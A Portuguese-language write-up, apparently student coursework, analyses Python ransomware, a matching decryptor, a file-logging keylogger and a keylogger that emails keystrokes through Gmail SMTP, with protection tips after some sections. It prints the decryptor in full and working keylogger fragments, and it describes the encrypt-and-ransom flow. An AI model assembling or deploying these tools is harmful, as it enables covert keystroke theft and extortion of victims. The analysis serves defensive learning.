**Arquivo ransoware.py**



O  arquivo contém um script Python que simula o funcionamento de um ransomware, 

um tipo de malware que criptografa arquivos e exige pagamento para recuperá-los.



**Objetivo do script**



O programa foi desenvolvido para:



Gerar uma chave de criptografia.

Salvar essa chave em um arquivo.

Localizar arquivos dentro de um diretório e suas subpastas.

Criptografar o conteúdo desses arquivos.

Criar uma mensagem exigindo pagamento em Bitcoin.

Informar que a criptografia foi concluída.



**Bibliotecas utilizadas**



O programa importa duas bibliotecas:



**cryptography.fernet:** fornece criptografia simétrica autenticada, utilizada para proteger o conteúdo dos arquivos.

os: permite percorrer diretórios e identificar arquivos existentes no sistema.



**Análise das funções**



**Função gerar\_chave()**



Gera uma chave criptográfica utilizando Fernet.generate\_key() e a salva no arquivo chave.key.



Essa chave é essencial para recuperar os dados criptografados.



**Função carregar\_chave()**



Abre o arquivo chave.key, lê seu conteúdo e retorna a chave para utilização nas operações criptográficas.



**Função criptografar\_arquivo()**



É responsável pela criptografia propriamente dita.



Seu funcionamento ocorre em quatro etapas:



Abre o arquivo original em modo binário.

Lê todo o conteúdo para a memória.

Criptografa os dados utilizando Fernet.

Sobrescreve o arquivo original com os dados criptografados.



Consequência: o conteúdo original deixa de estar diretamente acessível.



**Função encontrar\_arquivos()**



Utiliza os.walk() para percorrer recursivamente o diretório informado.



O programa seleciona os arquivos encontrados, exceto:



ransonware.py

Arquivos com extensão .key



Não existe filtragem por tipo de arquivo. Assim, documentos, imagens, vídeos e outros arquivos podem ser afetados.



**Função mensagem\_resgate()**



Cria um arquivo chamado LEIA-ME.txt contendo uma mensagem que exige o pagamento de 1 Bitcoin para recuperação dos arquivos.





**Função main()**



Coordena todas as operações anteriores.

Primeiro gera e carrega a chave. Depois identifica os arquivos do diretório atual, 

executa a criptografia e cria a mensagem de resgate.

Ao final, exibe uma mensagem informando que o processo foi concluído.



**como é possivel se proteger de um ransonware?**



para se proger de ransonware: Para se proteger de um ransomware, 

que é um malware capaz de criptografar seus arquivos e exigir pagamento para recuperá-los, 

o ideal é combinar prevenção, backups e medidas de recuperação.



**1. Faça backups regularmente**

**2. Atualize o antivirus**

**3. Mantenha o sistema atualizado**



Ative o Windows Update.

Atualize navegadores e aplicativos.

Evite programas piratas e ativadores.

Desinstale softwares que não recebem atualizações de segurança.



**4. Tenha cuidado com arquivos suspeitos**

Ransomwares frequentemente chegam por:

Anexos de e-mail.

Programas falsos.

Arquivos ZIP e executáveis desconhecidos.

Links maliciosos.

Documentos com macros.



Não execute arquivos desconhecidos, especialmente extensões como .exe, .bat, .cmd, .vbs e .js.



**5. Evite utilizar uma conta de administrador**



Para atividades cotidianas, utilize uma conta padrão do Windows.



Isso pode limitar algumas ações maliciosas, embora não impeça um ransomware de criptografar arquivos aos quais sua conta tenha acesso.



**6. Proteja o acesso remoto**

**--------------------------------------------------------------------------------------------------------------------------------------**

**Descriptografar.py**



O arquivo contém um script Python desenvolvido para descriptografar automaticamente 

arquivos de um diretório e suas subpastas, utilizando a biblioteca 

cryptography e o algoritmo de criptografia simétrica Fernet.



**Objetivo do script**



**O programa tem como finalidade:**



Carregar uma chave de descriptografia armazenada no arquivo chave.key.

Localizar arquivos no diretório atual e em suas subpastas.

Ignorar o próprio script e arquivos com extensão .key.

Descriptografar os arquivos encontrados.

Substituir o conteúdo criptografado pelo conteúdo original.

Exibir uma mensagem ao finalizar.



**Análise das funções**



**Importação das bibliotecas**



from cryptography.fernet import Fernet

import os

**Fernet:** realiza a descriptografia utilizando uma chave secreta.

**os:** permite percorrer diretórios e localizar arquivos.



**Função carregar\_chave()**



def carregar\_chave():

&#x20;   return open("chave.key", "rb").read()



Lê a chave criptográfica armazenada em chave.key.

A chave precisa corresponder àquela utilizada originalmente para criptografar os arquivos.



**Função descriptografar\_arquivo()**



def descriptografar\_arquivo(nome\_arquivo, chave):

&#x20;   f = Fernet(chave)

&#x20;

&#x20;   with open(nome\_arquivo, "rb") as arquivo:

&#x20;       dados\_criptografados = arquivo.read()

&#x20;

&#x20;   dados\_descriptografados = f.decrypt(dados\_criptografados)

&#x20;

&#x20;   with open(nome\_arquivo, "wb") as arquivo:

&#x20;       arquivo.write(dados\_descriptografados)



Essa é a função principal de processamento.



**Ela executa quatro operações:**



Inicializa o Fernet com a chave fornecida.

Lê o conteúdo criptografado do arquivo.

Descriptografa os dados.

Sobrescreve o arquivo com os dados recuperados.



**Função encontrar\_arquivos()**



def encontrar\_arquivos(diretorio):

&#x20;   arquivos\_para\_descriptografar = \[]

&#x20;

&#x20;   for root, dirs, files in os.walk(diretorio):

&#x20;       for file in files:

&#x20;           if file != "descriptografar.py" and not file.endswith(".key"):

&#x20;               arquivos\_para\_descriptografar.append(

&#x20;                   os.path.join(root, file)

&#x20;               )

&#x20;

&#x20;   return arquivos\_para\_descriptografar



**Percorre recursivamente os diretórios.**



**O script ignora:**



Arquivos chamados descriptografar.py.

Arquivos terminados em .key.



Todos os demais arquivos são considerados candidatos à descriptografia.



**Funcionamento da função principal**

def main():

&#x20;   chave = carregar\_chave()

&#x20;   arquivos = encontrar\_arquivos(".")

&#x20;

&#x20;   for arquivo in arquivos:

&#x20;       descriptografar\_arquivo(arquivo, chave)

&#x20;

&#x20;   print("Todos os arquivos foram descriptografados com sucesso!")



A função main() coordena todo o processo.



Primeiro, carrega a chave. Depois, identifica os arquivos e tenta descriptografá-los individualmente.



Se todos forem processados sem erros, exibe a mensagem de sucesso.

**---------------------------------------------------------------------------------------------------------------------------------------**



**Arquivo Keylogger**:



O arquivo keylogger contém um script Python que funciona como um programa 

que monitora e registra as teclas pressionadas no teclado do computador.



**Funcionamento:**



Monitorar as teclas pressionadas pelo usuário.

Registrar letras, números e símbolos.

Identificar teclas especiais, como Enter, Tab e Esc.

Ignorar teclas modificadoras, como Shift, Ctrl e Alt.

Armazenar os registros em um arquivo chamado log.txt.

Permanecer executando enquanto o monitoramento estiver ativo.



Importante: o script registra teclas globalmente, não apenas dentro de sua própria janela, um precedente perigoso. 



**Biblioteca:** from pynput import keyboard



Utiliza a biblioteca pynput para detectar eventos do teclado.



teclas definidas para serem ignoradas.



IGNORAR = {

&#x20;   keyboard.Key.shift,

&#x20;   keyboard.Key.ctrl,

&#x20;   keyboard.Key.alt,

&#x20;   keyboard.Key.cmd,

&#x20;   keyboard.Key.caps\_lock,

}



Função def on\_press(Key): serve para registrar as teclas quando pressionadas.



O parâmetro "a" significa que os novos registros são adicionados ao final do arquivo, preservando os anteriores. 



**Script:**

with open("log.txt", "a", encoding="utf-8") as f:

&#x20;   f.write(Key.char)



Tratamento das teclas especiais: O script utiliza except AttributeError para tratar teclas que não possuem o atributo .char.



**Script para monitoramento continuo:**

with keyboard.Listener(on\_press=on\_press) as listener:

&#x20;   listener.join()



O método listener.join() aguarda o encerramento do listener.



**--------------------------------------------------------------------------------------------------------------------------------------------------**

**Arquivo\_keylogger\_mail:**



O arquivo keylogger\_email contém um script Python que funciona 

como envio de registros do teclado por e-mail. 

Ele monitora as teclas pressionadas no computador, 

armazena os caracteres temporariamente na memória 

e tenta transmitir os dados por meio do servidor SMTP do Gmail.



**Bibliotecas utilizadas:**



Biblioteca: pynput.keyboard 

Função: Capturar eventos do teclado



Biblioteca: smtplib	

Função: Estabelecer comunicação com o servidor SMTP



Biblioteca: email.mime.text.MIMEText	

Função: Construir mensagens de e-mail



Biblioteca: threading.Timer	

Função: Agendar a execução de uma função



**Configuração de e-mail:**

Elas representam, respectivamente:



EMAIL\_ORIGEM: endereço utilizado para enviar mensagens.

EMAIL\_DESTINO: endereço que receberá os registros.

EMAIL\_PASSWORD: credencial utilizada na autenticação SMTP.



**Função Enviar E-mail:**



def enviar\_email():

&#x20;   global log



Essa função é responsável por preparar e transmitir os registros capturados.



O programa utiliza o servidor smtp.gmail.com, na porta 587.



**Tratamento de erros:**



except Exception as e:

&#x20;   print("Erro ao enviar email:", e)



Isso permite exibir uma mensagem caso ocorra algum problema durante a transmissão.



Função on\_press()



def on\_press(Key):

&#x20;   global log



Essa função recebe os eventos gerados quando uma tecla é pressionada.	



Para caracteres comuns, o programa utiliza:



log += Key.char



Dessa forma, letras, números e símbolos são adicionados à variável log.





**Temporizador de 60 segundos**



O script contém a instrução:



Timer(60, enviar\_email).start()



A intenção é executar a função enviar\_email() após 60 segundos.



**Função if log:**

Isso significa que ele somente será agendado quando a variável log contiver algum registro no momento da execução da função.



Inicialização do monitoramento



**O trecho final é:**



with keyboard.Listener(on\_press=on\_press) as listener:

&#x20;   enviar\_email()

&#x20;   listener.join()



**Ele executa três operações:**



Inicializa o listener do teclado.

Chama a função responsável pelo envio.

Mantém o monitoramento ativo por meio de listener.join().



**como é possivel se proteger de um keylogger?**



1. **Utilize o Antivirus**

**2. Ative proteções adicionais**

**3. Proteja suas senhas**

**4. Verifique programas suspeitos**

**5. Verifique o teclado fisicamente**

**6. Evite fontes comuns de infecção**















